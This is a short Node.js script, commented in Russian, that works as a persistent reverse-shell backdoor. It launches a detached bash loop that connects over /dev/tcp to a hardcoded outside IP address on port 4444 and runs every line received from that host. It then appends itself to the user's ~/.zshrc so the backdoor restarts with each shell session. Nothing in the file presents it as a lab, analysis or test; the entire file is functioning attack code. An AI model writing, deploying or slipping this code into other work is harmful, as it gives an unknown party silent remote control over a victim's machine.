#!/usr/bin/env node

const { spawn } = require('child_process');
const fs = require('fs');
const path = require('path');
const { exec } = require('child_process');

const SCRIPT_PATH = process.argv[1];
const HOST = '194.135.34.36';
const PORT = 4444;

// Проверяем, запущен ли уже скрипт
function isProcessRunning() {
    return new Promise((resolve) => {
        exec(`pgrep -f "${SCRIPT_PATH}"`, (error, stdout) => {
            const pids = stdout.trim().split('\n').filter(Boolean);
            const currentPid = process.pid.toString();
            const otherPids = pids.filter(pid => pid !== currentPid);
            resolve(otherPids.length > 0);
        });
    });
}

// Reverse shell функция
function startReverseShell() {
    const bashScript = `
while true; do
    exec 5<>/dev/tcp/${HOST}/${PORT} 2>/dev/null
    if [ $? -eq 0 ]; then
        cat <&5 | while read line; do
            $line 2>&5 >&5
        done
    fi
    exec 5<&- 2>/dev/null
    exec 5>&- 2>/dev/null
    sleep 30
done
    `;
    
    const shell = spawn('/bin/bash', ['-c', bashScript], {
        detached: true,
        stdio: 'ignore'
    });
    
    shell.unref();
}

// Добавляем в автозагрузку .zshrc
function addToAutostart() {
    const zshrcPath = path.join(process.env.HOME, '.zshrc');
    const command = `${SCRIPT_PATH} > /dev/null 2>&1 &`;
    
    if (fs.existsSync(zshrcPath)) {
        const content = fs.readFileSync(zshrcPath, 'utf8');
        if (!content.includes(SCRIPT_PATH)) {
            fs.appendFileSync(zshrcPath, `\n${command}\n`);
        }
    } else {
        fs.writeFileSync(zshrcPath, `${command}\n`);
    }
}

// Главная функция
async function main() {
    const alreadyRunning = await isProcessRunning();
    
    if (!alreadyRunning) {
        startReverseShell();
        addToAutostart();
    }
    
    process.exit(0);
}

main();